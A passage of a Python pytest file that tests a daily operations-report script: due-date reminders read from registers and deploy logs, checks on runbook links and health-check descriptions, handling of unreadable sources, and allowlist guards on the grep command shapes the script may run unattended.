    assert refdata.runbook == "infra/runbooks/reference-data.md#refdata-sweep-due"
    assert read.unreadable is None


def test_a_register_with_no_dated_row_is_an_unreadable_source_never_not_due(tmp_path):
    read = ops_daily.read_reminders(now=NOW, register=_register(tmp_path))
    assert read.unreadable and "Re-confirmation log" in read.unreadable, read.unreadable
    assert not [r for r in read.reminders if r.name == "refdata sweep"]


def test_the_real_register_yields_a_refdata_reminder():
    """The committed `REGISTER` default is what this exercises: it omits `register=` deliberately, so
    giving it a `tmp_path` fixture would move it off the path `main` takes."""
    read = ops_daily.read_reminders(now=NOW)
    assert read.unreadable is None, read.unreadable
    # The deploy log decides which nodes' patch passes and release reads join them.
    assert {r.name for r in read.reminders} - set(_PATCH_PASS_NAMES.values()) - {name for name, *_ in ops_daily.RELEASE_READS} == {
        "refdata sweep",
        "kraken bookkeeping",
    }


def _statements(root, *windows, provenance=True):
    root.mkdir()
    for name in windows:
        (root / name).mkdir()
        if provenance:
            (root / name / f"blockpit-{name}.csv.provenance.json").write_text("{}")
    return root


@pytest.mark.parametrize(
    "windows,now,status,owed",
    [
        ((), datetime(2026, 10, 30, 3, 0, tzinfo=timezone.utc), "due in 3 days (no window archived yet)", False),
        ((), datetime(2026, 11, 2, 3, 0, tzinfo=timezone.utc), "due in 0 days (no window archived yet)", True),
        (
            ("2026-07-01_2026-11-01",),
            datetime(2026, 11, 20, 3, 0, tzinfo=timezone.utc),
            "due in 12 days (newest window ends 2026-11-01)",
            False,
        ),
        (
            ("2026-07-01_2026-11-01", "2026-11-01_2026-12-01"),
            datetime(2027, 1, 5, 3, 0, tzinfo=timezone.utc),
            "OVERDUE by 3 days (newest window ends 2026-12-01)",
            True,
        ),
    ],
    ids=["first_window_ahead", "first_window_due", "next_window_ahead", "next_window_overdue"],
)
def test_the_bookkeeping_reminder_is_due_from_the_newest_archived_window(
    tmp_path, statements_off_the_mount, windows, now, status, owed
):
    _statements(statements_off_the_mount, *windows)
    read = ops_daily.read_reminders(now=now, register=_register(tmp_path, *_TWO_SWEEPS))
    bookkeeping = _reminder(read, "kraken bookkeeping")
    assert (bookkeeping.status, bookkeeping.owed) == (status, owed)
    assert bookkeeping.runbook == "infra/runbooks/bookkeeping.md#kraken-bookkeeping-due"
    assert read.unreadable is None


def test_a_window_without_a_provenance_file_is_passed_over(tmp_path, statements_off_the_mount):
    _statements(statements_off_the_mount, "2026-07-01_2026-11-01")
    (statements_off_the_mount / "2026-11-01_2026-12-01").mkdir()
    now = datetime(2026, 12, 3, 3, 0, tzinfo=timezone.utc)
    read = ops_daily.read_reminders(now=now, register=_register(tmp_path, *_TWO_SWEEPS))
    assert _reminder(read, "kraken bookkeeping").status == "OVERDUE by 1 days (newest window ends 2026-11-01)"


def _unreadable_statements(tmp_path, statements):
    read = ops_daily.read_reminders(
        now=NOW,
        register=_register(tmp_path, *_TWO_SWEEPS),
        statements=statements,
    )
    assert read.unreadable and "the statements tree could not be read" in read.unreadable, read.unreadable
    assert not [r for r in read.reminders if r.name == "kraken bookkeeping"]
    assert _reminder(read, "refdata sweep")


def test_an_empty_mountpoint_is_an_unreadable_source(tmp_path):
    (tmp_path / "automount").mkdir()
    _unreadable_statements(tmp_path, tmp_path / "automount" / "kraken-statements")


@pytest.mark.parametrize("where", ["mount", "tree", "window"])
def test_a_listing_that_fails_is_an_unreadable_source(tmp_path, monkeypatch, statements_off_the_mount, where):
    if where != "mount":
        _statements(statements_off_the_mount, "2026-07-01_2026-11-01")
    target = {
        "mount": statements_off_the_mount.parent,
        "tree": statements_off_the_mount,
        "window": statements_off_the_mount / "2026-07-01_2026-11-01",
    }[where]
    listing = Path.iterdir

    def failing(path):
        if path == target:
            raise OSError("Input/output error")
        return listing(path)

    monkeypatch.setattr(Path, "iterdir", failing)
    _unreadable_statements(tmp_path, statements_off_the_mount)


_PATCH_PASS_HOSTS = [host for host, _ in ops_daily.PATCH_PASSES]
_PATCH_PASS_NAMES = {host: f"{ops_daily.ssh_alias(host)} patch pass" for host in _PATCH_PASS_HOSTS}


def test_both_nodes_owe_a_monthly_patch_pass():
    assert ops_daily.PATCH_PASSES == (
        ("zcrypto-mon", "infra/runbooks/mon.md#mon-patch-pass"),
        ("zcrypto-hc", "infra/runbooks/hc.md#hc-patch-pass"),
    )


def _converge(ts: str, *, limit, tags="", skip_tags="", rc=0, playbook="site.yml", extra_vars=None) -> dict:
    return {
        "ts": ts,
        "limit": limit,
        "tags": tags,
        "skip_tags": skip_tags,
        "rc": rc,
        "playbook": playbook,
        "extra_vars": extra_vars or {},
    }


def _deploy_log(tmp_path, *rows):
    log = tmp_path / "deploy-log.jsonl"
    log.write_text("".join(json.dumps(row) + "\n" for row in rows))
    return log


def _node_log(host: str) -> tuple[dict, ...]:
    return (
        _converge("2026-10-06T09:00:00Z", limit=host),  # the node's first converge
        _converge("2026-11-03T10:00:00Z", limit=host),  # a patch pass's re-converge
        _converge("2026-11-20T10:00:00Z", limit=host, tags="mon"),  # a token re-mint or a replaced secret, which is no pass
        _converge("2026-11-21T10:00:00Z", limit=host, rc=2),  # a full converge that failed
        _converge("2026-11-22T10:00:00Z", limit="zcrypto-ops"),
        _converge("2026-11-23T10:00:00Z", limit=host, playbook="bootstrap.yml"),
        _converge("2026-11-24T10:00:00Z", limit=host, skip_tags="engine"),  # a converge that skipped a tag, which is no full one
    )


@pytest.mark.parametrize(("host", "runbook"), ops_daily.PATCH_PASSES, ids=_PATCH_PASS_HOSTS)
@pytest.mark.parametrize(
    "now,status,owed",
    [
        (datetime(2026, 11, 28, 3, 0, tzinfo=timezone.utc), "due in 5 days", False),
        (datetime(2026, 12, 3, 3, 0, tzinfo=timezone.utc), "due in 0 days", True),
        (datetime(2026, 12, 9, 3, 0, tzinfo=timezone.utc), "OVERDUE by 6 days", True),
    ],
)
def test_a_nodes_patch_pass_is_due_a_month_after_its_last_full_converge(tmp_path, host, runbook, now, status, owed):
    read = ops_daily.read_reminders(
        now=now,
        register=_register(tmp_path, *_TWO_SWEEPS),
        deploy_log=_deploy_log(tmp_path, *_node_log(host)),
    )
    patch = _reminder(read, _PATCH_PASS_NAMES[host])
    assert patch.status.startswith(status) and "2026-11-03" in patch.status, patch.status
    assert patch.owed is owed
    assert patch.runbook == runbook
    assert read.unreadable is None


@pytest.mark.parametrize("host", _PATCH_PASS_HOSTS)
@pytest.mark.parametrize("rows", ["an empty log", "no full converge of the node"])
def test_a_host_with_no_full_converge_on_record_owes_no_patch_pass(tmp_path, host, rows):
    others = [other for other in _PATCH_PASS_HOSTS if other != host]
    log = [_converge("2026-08-20T10:00:00Z", limit=other) for other in others]
    if rows == "no full converge of the node":
        log += _node_log(host)[2:]
    read = ops_daily.read_reminders(
        now=NOW,
        register=_register(tmp_path, *_TWO_SWEEPS),
        deploy_log=_deploy_log(tmp_path, *log),
    )
    assert read.unreadable is None, read.unreadable
    assert {r.name for r in read.reminders} == {"refdata sweep", "kraken bookkeeping"} | {_PATCH_PASS_NAMES[o] for o in others}


def test_a_hosts_malformed_row_leaves_the_next_hosts_patch_pass_read(tmp_path, monkeypatch):
    first = ops_daily.PATCH_PASSES[0][0]
    monkeypatch.setattr(ops_daily, "PATCH_PASSES", (*ops_daily.PATCH_PASSES, ("zcrypto-red", "infra/runbooks/capture.md")))
    read = ops_daily.read_reminders(
        now=NOW,
        register=_register(tmp_path, *_TWO_SWEEPS),
        deploy_log=_deploy_log(
            tmp_path, _converge("not-a-date", limit=first), _converge("2026-08-20T10:00:00Z", limit="zcrypto-red")
        ),
    )
    assert read.unreadable and read.unreadable.count("the deploy log could not be read") == 1, read.unreadable
    assert _reminder(read, "red patch pass").status.startswith("due in 22 days")
    assert f"{ops_daily.ssh_alias(first)} patch pass" not in {r.name for r in read.reminders}


def test_a_deploy_log_that_cannot_be_opened_is_noted_once_however_many_hosts_read_it(tmp_path, monkeypatch):
    monkeypatch.setattr(ops_daily, "PATCH_PASSES", (*ops_daily.PATCH_PASSES, ("zcrypto-red", "infra/runbooks/capture.md")))
    read = ops_daily.read_reminders(
        now=NOW,
        register=_register(tmp_path, *_TWO_SWEEPS),
        deploy_log=tmp_path,
    )
    assert read.unreadable and read.unreadable.count("the deploy log could not be read") == 1, read.unreadable
    assert not [r for r in read.reminders if r.name.endswith("patch pass")]


def test_the_onchain_node_owes_a_monthly_release_read():
    assert ops_daily.RELEASE_READS == (
        ("onchain-node release read", "zcrypto-ops", "ops_bitcoind_image_id", "infra/runbooks/ops-node.md#onchain-node-release"),
    )


_NODE_IMAGE = {"ops_bitcoind_image_id": "sha256:" + "ab" * 32}


def _release_log() -> tuple[dict, ...]:
    return (
        _converge("2026-10-06T09:00:00Z", limit="zcrypto-ops", extra_vars=_NODE_IMAGE),  # the node's first install
        _converge("2026-11-03T10:00:00Z", limit="zcrypto-ops", extra_vars=_NODE_IMAGE),  # a release read's converge
        # a routine ops roll, which hands no image id
        _converge("2026-11-20T10:00:00Z", limit="zcrypto-ops", tags="ops", extra_vars={"ops_image_digest": "sha256:" + "cd" * 32}),
        _converge("2026-11-21T10:00:00Z", limit="zcrypto-ops", rc=2, extra_vars=_NODE_IMAGE),  # a converge that failed
        _converge("2026-11-22T10:00:00Z", limit="zcrypto-mon", extra_vars=_NODE_IMAGE),  # another host's
        _converge("2026-11-23T10:00:00Z", limit="zcrypto-ops"),  # a full converge naming no image id
    )


@pytest.mark.parametrize(
    "now,status,owed",
    [
        (datetime(2026, 11, 28, 3, 0, tzinfo=timezone.utc), "due in 5 days", False),
        (datetime(2026, 12, 3, 3, 0, tzinfo=timezone.utc), "due in 0 days", True),
        (datetime(2026, 12, 9, 3, 0, tzinfo=timezone.utc), "OVERDUE by 6 days", True),
    ],
)
def test_the_release_read_is_due_a_month_after_the_last_converge_naming_the_nodes_image(tmp_path, now, status, owed):
    read = ops_daily.read_reminders(
        now=now,
        register=_register(tmp_path, *_TWO_SWEEPS),
        deploy_log=_deploy_log(tmp_path, *_release_log()),
    )
    ((name, _, naming, runbook),) = ops_daily.RELEASE_READS
    release = _reminder(read, name)
    assert release.status == f"{status} (last converge naming {naming} 2026-11-03)", release.status
    assert release.owed is owed
    assert release.runbook == runbook
    assert read.unreadable is None


_MONTHLY_RUNBOOKS = [(_PATCH_PASS_NAMES[host], runbook) for host, runbook in ops_daily.PATCH_PASSES] + [
    (name, runbook) for name, _, _, runbook in ops_daily.RELEASE_READS
]


@pytest.mark.parametrize(("name", "runbook"), _MONTHLY_RUNBOOKS, ids=[runbook.split("#")[1] for _, runbook in _MONTHLY_RUNBOOKS])
def test_each_monthly_reminder_is_named_as_its_runbook_section_reads(name, runbook):
    path, anchor = runbook.split("#")
    _, section = (Path(__file__).resolve().parents[1] / path).read_text().split(f'<a name="{anchor}"></a>')
    section = section.split('\n<a name="')[0]
    assert f"`OWED {name}`" in section, f"{runbook} does not read the reminder's name"


def test_every_runbook_citation_the_instrument_itself_prints_resolves():
    """Every `infra/runbooks/<file>#<anchor>` the instrument prints reaches a paged operator verbatim,
    and a rename of a cited section -- spec 00107 D6 rewrote both -- would leave this module's copy
    rotting silently, so the guard scans the module's source rather than pinning the constants."""
    cited = set(re.findall(r"infra/runbooks/([A-Za-z0-9._-]+\.md)#([A-Za-z0-9_-]+)", _SCRIPT.read_text()))
    assert cited, "no runbook citation found in the instrument -- this guard has gone vacuous, not clean"
    anchors = {f"{p.name}#{a}" for p in _RUNBOOKS.glob("*.md") for a in re.findall(r'<a name="([^"]+)"></a>', p.read_text())}
    assert {f"{f}#{a}" for f, a in cited} <= anchors, sorted({f"{f}#{a}" for f, a in cited} - anchors)


# --- spec 00107 D2: the reminders reach the report and the paragraph ----------------------------------------


def test_an_owed_reminder_reports_and_never_blocks():
    """Spec 00107 D2: the reminder is a finding in the report, not an exit code -- a calendar date
    passing is not a fleet defect. It reaches the markdown AND the journal paragraph, because the
    paragraph is what gets pasted."""
    owed = ops_daily.RemindersRead(
        reminders=[
            ops_daily.Reminder(
                "refdata sweep",
                "OVERDUE by 6 days (last sweep 2026-08-04)",
                owed=True,
                runbook="infra/runbooks/reference-data.md#refdata-sweep-due",
            ),
            ops_daily.Reminder(
                "kraken bookkeeping",
                "due in 12 days (newest window ends 2026-11-01)",
                owed=False,
                runbook="infra/runbooks/bookkeeping.md#kraken-bookkeeping-due",
            ),
        ]
    )
    r = _report(reminders=owed)
    assert r.exit_code == 0, r.exit_code
    md = r.markdown()
    assert "## Reminders" in md and "OWED refdata sweep: OVERDUE by 6 days" in md and "#refdata-sweep-due" in md, md
    assert "ok kraken bookkeeping: due in 12 days" in md, md
    para = r.journal_paragraph()
    assert "reminders OWED refdata sweep: OVERDUE by 6 days" in para, para
    assert "OWED kraken bookkeeping" not in para, para  # the marker discriminates; it is not decoration


def test_an_unreadable_reminder_source_exits_2_like_every_other_source():
    r = _report(reminders=ops_daily.RemindersRead(unreadable="the statements tree could not be read: Input/output error"))
    assert r.exit_code == 2 and "statements tree could not be read" in r.markdown()


def test_the_report_refuses_to_be_built_without_a_reminders_read():
    """A default that reads as 'nothing due' is the silent gap this iteration closes, so `build_report`
    carries no default for `reminders`: omitting it raises rather than reporting an unread source as
    clean. `Report.reminders` gaining a default later would not be caught here -- this pins the call."""
    with pytest.raises(TypeError):
        ops_daily.build_report(
            alerts=ops_daily.AlertsRead(),
            logs=ops_daily.LogsRead(),
            deadmen=ops_daily.DeadmenRead(),
            verdict=[],
            deploys=[],
            now=NOW,
        )


# --- spec 00107 D5: the dead-man descriptions are checked, not generated ---------------------------------------

_GOOD_LINK = "infra/runbooks/ops-node.md#zcrypto-ops-archive-pull-stalled"
_CLEAN_DESC = f"Pings on a clean overlay-writer cycle. Runbook: {_GOOD_LINK}"


def test_a_description_carrying_an_internal_token_is_a_finding_named_per_check():
    """These descriptions are read from a phone with nothing open and hand-written in a SaaS, so
    internal vocabulary stays out of them: every banned token in one description is its own
    finding, named per check, and a clean description yields none."""
    checks = [
        {
            "name": "zcrypto-engine-shadow",
            "desc": "Phase-6 shadow engine, spec 00050. Runbook: infra/runbooks/engine.md#zcrypto-engine-cycle-stale",
        },
        {
            "name": "zcrypto-gate-verify",
            "desc": "Gate export, see T0083 and iter-120. Runbook: infra/runbooks/gate.md#zcrypto-gate-exporter-stale",
        },
        {"name": "clean", "desc": _CLEAN_DESC},
    ]
    findings = ops_daily.check_descriptions(checks)
    engine = [f for f in findings if f.startswith("`zcrypto-engine-shadow`")]
    assert {t for f in engine for t in ("Phase-6", "spec 00050") if repr(t) in f} == {"Phase-6", "spec 00050"}, findings
    gate = [f for f in findings if f.startswith("`zcrypto-gate-verify`")]
    assert {t for f in gate for t in ("T0083", "iter-120") if repr(t) in f} == {"T0083", "iter-120"}, findings
    assert not [f for f in findings if f.startswith("`clean`")], findings
    assert len(findings) == 4, findings


def test_a_missing_or_dangling_runbook_link_is_a_finding():
    """A finding is raised unless a `Runbook: ` prefix introduces a link whose anchor lives in the
    file it names -- it is the prefixed link that is judged, so a resolving mention ahead of a dead
    one does not rescue it."""
    checks = [
        {"name": "dangling", "desc": "Runbook: infra/runbooks/ops.md#no-such-anchor"},
        {"name": "wrong-file", "desc": "Runbook: infra/runbooks/capture.md#zcrypto-ops-archive-pull-stalled"},
        {"name": "linkless", "desc": "Pings every minute."},
        {"name": "prefixless", "desc": "Context in infra/runbooks/ops-node.md#zcrypto-ops-archive-pull-stalled, no link."},
        {
            "name": "passing-mention-first",
            "desc": "Context in infra/runbooks/ops-node.md#zcrypto-ops-archive-pull-stalled. Runbook: infra/runbooks/ops.md#no-such-anchor",
        },
        {"name": "clean", "desc": _CLEAN_DESC},
    ]
    findings = ops_daily.check_descriptions(checks)
    expected = ["`dangling`", "`linkless`", "`passing-mention-first`", "`prefixless`", "`wrong-file`"]
    assert sorted(f.split(":")[0] for f in findings) == expected, findings


def test_a_check_with_no_description_at_all_is_a_finding_not_a_pass():
    assert ops_daily.check_descriptions([{"name": "bare"}]) == [
        "`bare`: no `Runbook: infra/runbooks/<file>#<anchor>` in its description"
    ]


def test_a_working_link_is_not_a_finding_for_how_its_prefix_was_typed():
    """The prefix marks a citation, not a format: it is the loose half of the match while the
    `infra/runbooks/` path stays exact, because this check detects and cannot repair -- a finding
    against a link that works costs a line in every daily report until a human edits it."""
    checks = [
        {"name": "exact", "desc": f"Runbook: {_GOOD_LINK}"},
        {"name": "lower", "desc": f"runbook: {_GOOD_LINK}"},
        {"name": "nospace", "desc": f"Runbook:{_GOOD_LINK}"},
        {"name": "twospace", "desc": f"Runbook:  {_GOOD_LINK}"},
        {"name": "newline", "desc": f"Runbook:\n{_GOOD_LINK}"},
    ]
    assert ops_daily.check_descriptions(checks) == []


def test_every_prefixed_link_is_judged_not_only_the_first():
    """One citation resolving says nothing about the next: a description whose SECOND link is dead
    still sends the operator to a fragment that scrolls nowhere, and the finding names that link."""
    checks = [{"name": "second-dead", "desc": f"Runbook: {_GOOD_LINK} and Runbook: infra/runbooks/ops.md#no-such-anchor"}]
    assert ops_daily.check_descriptions(checks) == [
        "`second-dead`: its runbook link infra/runbooks/ops.md#no-such-anchor resolves to no anchor"
    ]


def test_the_deadmen_read_checks_the_descriptions_it_fetched(monkeypatch):
    monkeypatch.setattr(ops_daily, "_readonly_key", lambda: "hcr_fake")
    prom = {"data": {"result": [{"metric": {}, "value": [1, "0"]}]}}
    direct = {
        "checks": [
            {
                "name": "zcrypto-engine-shadow",
                "desc": "T0083 retagged. Runbook: infra/runbooks/engine.md#zcrypto-engine-cycle-stale",
            },
            {"name": "zcrypto-gate-verify", "desc": _CLEAN_DESC},
        ]
    }
    read = ops_daily.read_deadmen("tok", opener=_canned(prom, direct))
    assert read.unreadable is None
    assert read.description_findings == ["`zcrypto-engine-shadow`: its description carries the internal token 'T0083'"], (
        read.description_findings
    )


def test_a_runbook_read_failure_during_the_descriptions_check_is_named_as_such_not_as_healthchecks(monkeypatch):
    """A runbook read that fails is a finding about the RUNBOOKS, the checks it fetched stay read, and
    `description_findings` stays `None` -- a check that never ran must not print as one that ran and
    found nothing."""
    monkeypatch.setattr(ops_daily, "_readonly_key", lambda: "hcr_fake")
    monkeypatch.setattr(ops_daily, "check_descriptions", lambda checks: (_ for _ in ()).throw(OSError("runbooks unreadable")))
    prom = {"data": {"result": [{"metric": {}, "value": [1, "0"]}]}}
    read = ops_daily.read_deadmen("tok", opener=_canned(prom, {"checks": [{"name": "x", "desc": _CLEAN_DESC}]}))
    assert len(read.via_healthchecks) == 1 and read.description_findings is None, read.description_findings
    assert read.unreadable and "runbooks" in read.unreadable and "healthchecks.io" not in read.unreadable, read.unreadable
    markdown = _report(deadmen=read).markdown()
    assert "descriptions: all" not in markdown, markdown


def test_a_description_finding_reaches_the_report_and_the_paragraph_and_never_blocks():
    """Spec 00107 D5: a description finding is a report line and a journal clause, never the exit
    code -- a hand-written SaaS field no repo change touches would otherwise hold the pass at
    `attention` every day."""
    deadmen = ops_daily.DeadmenRead(
        via_prometheus=0.0,
        via_healthchecks=[{"name": "x"}],
        description_findings=["`x`: its description carries the internal token 'T0083'"],
    )
    r = _report(deadmen=deadmen)
    assert r.exit_code == 0, r.exit_code
    md = r.markdown()
    assert "- description: `x`: its description carries the internal token 'T0083'" in md, md
    assert "**Verdict: all-clear** (exit 0)" in md, md
    assert "- descriptions: all" not in md, md  # the finding line and the all-clear line are exclusive
    assert "1 description finding" in r.journal_paragraph(), r.journal_paragraph()


def test_clean_descriptions_say_so_in_the_report_and_stay_out_of_the_paragraph():
    """`description_findings=[]` is the CHECKED-and-clean state, and the only one that may print the
    all-clear line -- the default `None` means the check did not run."""
    r = _report(
        deadmen=ops_daily.DeadmenRead(via_prometheus=0.0, via_healthchecks=[{"name": "a"}, {"name": "b"}], description_findings=[])
    )
    assert r.exit_code == 0
    assert "- descriptions: all 2 carry a resolving runbook link and no internal token" in r.markdown(), r.markdown()
    assert "description finding" not in r.journal_paragraph()


def test_todays_real_descriptions_all_pass():
    """The true positive: a check that refuses everything is not a check."""
    checks = json.loads((Path(__file__).resolve().parent / "fixtures" / "healthchecks_descriptions.json").read_text())
    assert len(checks) == 13, len(checks)
    assert ops_daily.check_descriptions(checks) == []


# --- T0168: the claims the pass rests on that nothing asserted -------------------------------------------------


def _dies_mid_read():
    """An opener whose 200 fails while its BODY is read, rather than at open like every other fixture."""

    class _TruncatedBody:
        def read(self, *args):
            raise http.client.IncompleteRead(b"")

    @contextlib.contextmanager
    def opener(request, timeout=None):
        yield _TruncatedBody()

    return opener


@pytest.mark.parametrize(
    ("reader", "source"),
    [
        ("read_alerts", "the rules API"),
        ("read_logs", "the log plane"),
        ("read_deadmen", "the dead-man count"),
    ],
)
def test_a_body_that_dies_mid_read_is_an_unreadable_source_on_every_reader(reader, source, monkeypatch):
    """Each reader reports a truncated body as ITS OWN unreadable source instead of raising -- the read
    side of `_UNREACHABLE`, which every fixture that fails at open leaves unexercised."""
    monkeypatch.setattr(ops_daily, "_readonly_key", lambda: "k")
    extra = {
        "read_alerts": {"now": NOW, "window": DAY},
        "read_logs": {"window": DAY},
        "read_deadmen": {},
    }[reader]
    read = getattr(ops_daily, reader)("tok", opener=_dies_mid_read(), **extra)
    assert read.unreadable is not None, f"{reader} read a body that died mid-read as a clean source"
    assert source in read.unreadable, read.unreadable


def test_the_reminders_field_of_the_report_carries_no_default():
    """`Report.reminders` carries neither default, so no caller can build a Report whose reminders
    source was never read and which reports nothing due."""
    (reminders,) = [f for f in dataclasses.fields(ops_daily.Report) if f.name == "reminders"]
    assert reminders.default is dataclasses.MISSING, reminders.default
    assert reminders.default_factory is dataclasses.MISSING, reminders.default_factory


# Counted from the committed script as OCCURRENCES of the interpolation, never as lines carrying it:
# two endpoints on one line is an ordinary edit, and the binding on its own line carries no `{...}`.
_GRAFANA_URL_SITES = 3


def test_every_site_that_builds_a_grafana_url_is_pinned():
    """The instrument's source carries the literal `{GRAFANA_URL}` exactly `_GRAFANA_URL_SITES` times,
    so an endpoint added or dropped reds."""
    lines = [line.strip() for line in _SCRIPT.read_text().splitlines() if line.count("{GRAFANA_URL}")]
    sites = sum(line.count("{GRAFANA_URL}") for line in lines)
    assert sites == _GRAFANA_URL_SITES, (
        f"{sites} sites build a URL from GRAFANA_URL, pinned at {_GRAFANA_URL_SITES} -- pin the new one in "
        "`test_every_endpoint_the_instrument_builds_is_pinned` and raise `_GRAFANA_URL_SITES`:\n" + "\n".join(lines)
    )


# grep takes its pattern from somewhere other than operand 0 through these options and no others --
# its own closed set, `-e`/`--regexp` naming the pattern and `-f`/`--file` a file holding it. Each is
# probed alone, a long one with its value attached, and a short one inside a two-letter cluster.
_GREP_PATTERN_SOURCES = ("-e", "--regexp", "-f", "--file")
_GREP_PATTERN_SOURCE_TOKENS = [
    token
    for source in _GREP_PATTERN_SOURCES
    for token in (
        [source, f"{source}=X"]
        if source.startswith("--")
        else [source, *(f"-{source[1]}{c}" for c in string.ascii_letters), *(f"-{c}{source[1]}" for c in string.ascii_letters)]
    )
]


def _shape_admits_flag(shape, token: str) -> bool:
    """Whether `_match_shape` would consume `token` as a flag of `shape` rather than as an operand."""
    return token.partition("=")[0] in shape.flags or bool(shape.short and re.fullmatch(shape.short, token))


def test_no_grep_shape_admits_a_pattern_source_option():
    """`_reads_only_safe_paths` skips grep's operand 0 as its pattern: in every table discovered off
    the module, no grep shape admits a probed spelling of grep's pattern-source options."""
    tables = sorted(name for name in vars(ops_daily) if name.endswith("_SHAPES"))
    assert tables, "no shape table discovered -- the sweep, not the classifier, is what failed"
    greps = [(name, shape) for name in tables for shape in getattr(ops_daily, name) if shape.head == ("grep",)]
    assert greps, f"no grep shape discovered in {tables} -- the sweep, not the classifier, is what failed"
    admitted = [(name, token) for name, shape in greps for token in _GREP_PATTERN_SOURCE_TOKENS if _shape_admits_flag(shape, token)]
    assert not admitted, (
        f"grep shapes admitting a pattern-source option: {admitted} -- such an option takes the pattern, "
        "leaving a FILE at the operand `_reads_only_safe_paths` skips"
    )


# `-R` on both binaries and `-S` on ugrep follow a symlink met while descending a spelled directory,
# where `-r` does not, so the letter reads a file no operand names. Three commands are not the claim,
# and neither is one spelling: the sweep runs over every grep shape the module discovers, and the
# two-character forms catch a cluster that gains the letter only in company.
_GREP_DEREFERENCING_TOKENS = [
    *(f"-{d}" for d in "RS"),
    *(f"-{d}{c}" for d in "RS" for c in string.ascii_letters),
    *(f"-{c}{d}" for d in "RS" for c in string.ascii_letters),
]
# Long forms are read as a PREFIX, not as a list: GNU accepts every unambiguous abbreviation of
# `--dereference-recursive`, and ugrep spells the same hazard `--dereference` and
# `--dereference-files`, so no enumeration of them can be complete and one prefix holds them all.
_GREP_DEREFERENCING_PREFIX = "--der"


def _grep_shapes():
    tables = sorted(name for name in vars(ops_daily) if name.endswith("_SHAPES"))
    assert tables, "no shape table discovered -- the sweep, not the classifier, is what failed"
    found = [(name, i, shape) for name in tables for i, shape in enumerate(getattr(ops_daily, name)) if shape.head == ("grep",)]
    assert found, f"no grep shape discovered in {tables} -- the sweep, not the classifier, is what failed"
    return found


def test_no_grep_shape_admits_a_dereferencing_option():
    """No grep shape the module exposes admits a probed short spelling, or any `--der...` long one."""
    admitted = [
        (name, i, token)
        for name, i, shape in _grep_shapes()
        for token in _GREP_DEREFERENCING_TOKENS
        if _shape_admits_flag(shape, token)
    ]
    admitted += [
        (name, i, flag) for name, i, shape in _grep_shapes() for flag in shape.flags if flag.startswith(_GREP_DEREFERENCING_PREFIX)
    ]
    assert not admitted, (
        f"grep shapes admitting a dereferencing option: {admitted} -- such a flag follows a symlink "
        "met below the operand, reading a file the spelled-path check never sees"
    )


# The surface itself is pinned, so a flag or cluster added to a grep shape reds here and is justified
# where it is read rather than merely typed into the table. Keyed by POSITION, not by table name:
# `_matches` returns the FIRST shape that matches, so a second grep shape inserted ahead of the
# pinned one decides, and a name-keyed pin would keep only the last.
_GREP_SHAPE_SURFACE = [
    ("_FILTER_SHAPES", 6, ("-A", "-B", "-C"), r"-[iEvnoclqFwxa]{1,8}|-[ABC]\d{1,3}"),
    ("_FIRST_STAGE_SHAPES", 22, ("--include", "-A", "-B", "-C"), r"-[iEvnoclqrFwxsah]{1,8}|-[ABC]\d{1,3}"),
]


def test_the_grep_shapes_admit_exactly_the_pinned_surface():
    """Every grep shape the module exposes, in its own table position, admits exactly what is pinned."""
    surface = [(name, i, tuple(sorted(shape.flags)), shape.short) for name, i, shape in _grep_shapes()]
    assert surface == _GREP_SHAPE_SURFACE, (
        f"the grep shapes' admitted surface moved:\n  found:  {surface}\n  pinned: {_GREP_SHAPE_SURFACE}\n"
        "a widened surface is a new class of command the daily pass may run unattended"
    )


_ALERTS = Path(__file__).resolve().parents[1] / "infra/grafana/alerts.yaml"
_METRIC = re.compile(r"zcrypto_[a-z_]+")


def _rules_reading(metric: str, rules: list[dict]) -> list[dict]:
    return [r for r in rules if any(metric in (q.get("model") or {}).get("expr", "") for q in r.get("data", []))]


def test_each_bounded_verdict_check_agrees_with_the_rule_it_mirrors():
    """A bounded check and its owning rule agree at every value probed from zero to just past the
    threshold, which is read out of `alerts.yaml` on both sides rather than restated here."""
    rules = yaml.safe_load(_ALERTS.read_text())["rules"]
    # The checks that mirror a threshold rule: bounded AND naming one metric. The `up` pair is bounded
    # and names none, so a rule cannot be found for it and it is not one of these.
    mirrored = [(n, e, b) for n, e, b in ops_daily.VERDICT_CHECKS if b is not None and len(set(_METRIC.findall(e))) == 1]
    assert [n for n, _, _ in mirrored] == ["engine cycle age", "reconcile source lag", "logship drops"], mirrored

    disagreements = []
    for name, expr, bound in mirrored:
        (metric,) = set(_METRIC.findall(expr))
        owning = _rules_reading(metric, rules)
        assert len(owning) == 1, f"{name}: {metric} is read by {[r['uid'] for r in owning]}, so no single rule owns it"
        (rule,) = owning
        (node,) = [d for d in rule["data"] if d["refId"] == rule["condition"]]
        (condition,) = node["model"]["conditions"]
        # The complement below reads `gt` as "healthy at or below"; another evaluator would invert it.
        assert condition["evaluator"]["type"] == "gt", f"{name}: {rule['uid']} evaluates {condition['evaluator']}"
        (threshold,) = condition["evaluator"]["params"]
        # Across the interval the rule leaves quiet, not at its edge alone: a bound narrowed from
        # BELOW -- `1000 <= v <= 16500` -- agrees at the threshold and above it while failing every
        # freshly completed cycle, which the pass would report as a FAIL on a healthy fleet.
        for probe in sorted({float(threshold) * i / 8 for i in range(9)} | {float(threshold) + 1}):
            fires = probe > threshold
            if bound(probe) != (not fires):
                disagreements.append(f"{name} vs {rule['uid']} at {probe}: check ok={bound(probe)}, rule fires={fires}")
    assert not disagreements, disagreements


def test_the_healthchecks_fixture_carries_no_key_the_read_only_fetch_never_returns():
    fixture = Path(__file__).resolve().parent / "fixtures" / "healthchecks_descriptions.json"
    definitions = {"name", "tags", "desc", "grace", "manual_resume", "timeout", "schedule", "tz"}
    extra = sorted({key for check in json.loads(fixture.read_text()) for key in check} - definitions)
    assert not extra, f"the fixture grew {extra}, which the read-only fetch does not return"


# --- T0168 item F: a failed unattended upgrade on the host holding the live trade key -------------------------


# What `zcrypto-main` measured on host `zcrypto` on 2026-09-06, transcribed rather than invented --
# systemd's human timestamp form included, which is the form the parser has to read. The values drift
# with the next patch, so what is pinned here is their SHAPE, and the clock is the measurement's own
# rather than the real one.
_MEASURED_RAN = "Sun 2026-09-06 06:38:58 UTC"
_MEASURED_STAMP = datetime(2026, 9, 6, 6, 38, 58, tzinfo=timezone.utc)
_UPGRADE_NOW = datetime(2026, 9, 6, 12, 0, tzinfo=timezone.utc)


_GIB = 1024**3


def _host_answering(**overrides):
    """A runner answering each host read with that read's own `key=value` lines.

    Routed on the block, not merged into one reply: two readers ask the same runner for disjoint
    key sets, and a single dict carrying both would let either reader pass while asking for the
